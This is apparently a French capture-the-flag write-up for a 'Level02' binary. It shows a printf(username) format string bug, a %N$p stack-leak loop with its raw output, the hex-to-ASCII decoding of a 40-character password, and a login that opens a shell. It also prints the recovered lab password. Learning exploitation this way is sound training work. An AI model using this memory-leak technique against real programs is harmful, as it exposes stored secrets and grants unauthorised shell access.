# Level02 - Format String Vulnerability

## Analyse du code

```c
if (strncmp(real_password, password_input, 41) == 0) {
    printf("Greetings, %s!\n", username);  // ✓ Safe
    system("/bin/sh");
}

// ⚠️ VULNERABLE
printf(username);  // Format string bug!
puts(" does not have access!");
```

**Vulnérabilité** : `printf(username)` sans format string → on peut contrôler ce qui s'affiche.

---

## Stratégie

1. Mettre un format string dans `username` (ex: `%p` = print pointer)
2. Leaker la stack pour trouver où le vrai password a été stocké
3. Convertir les valeurs hex → ASCII pour récupérer le password

---
## Exploitation

### Étape 1 : Leaker la mémoire

```bash
python2 script1.py | grep "does not have access"
```

Le script teste `%1$p`, `%2$p`, ... jusqu'à `%100$p` pour afficher le contenu de la stack.

Output:

```
0x7fffffffe4d0 does not have access!
(nil) does not have access!
0x41 does not have access!
0x2a2a2a2a2a2a2a2a does not have access!
0x2a2a2a2a2a2a2a2a does not have access!
0x7fffffffe6c8 does not have access!
0x1f7ff9a08 does not have access!
0x44434241 does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
0x100000000 does not have access!
(nil) does not have access!
0x756e505234376848 does not have access!
0x45414a3561733951 does not have access!
0x377a7143574e6758 does not have access!
0x354a35686e475873 does not have access!
0x48336750664b394d does not have access!
0xfeff00 does not have access!
0x7024383225 does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
(nil) does not have access!
```

Output clé (5 adresses consécutives) :
```
0x756e505234376848 does not have access!
0x45414a3561733951 does not have access!
0x377a7143574e6758 does not have access!
0x354a35686e475873 does not have access!
0x48336750664b394d does not have access!
```

Ces 5 valeurs = **le password sur la stack** (5 × 8 bytes = 40 bytes).


---

### Étape 2 : Convertir hex → ASCII (endianness)

**Chaque valeur est en little-endian, donc on lit à l'envers.**

![alt text](image.png)

**Concaténer :** `Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H`

---

### Étape 3 : Login

```bash
./level02
Username: hello
Password: Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H
Greetings, hello!
$
```

On vas pouvoir cat le `/home/users/level03/.pass` mais on ce rend compte que c'est le meme mots de passe qu'on a recupere.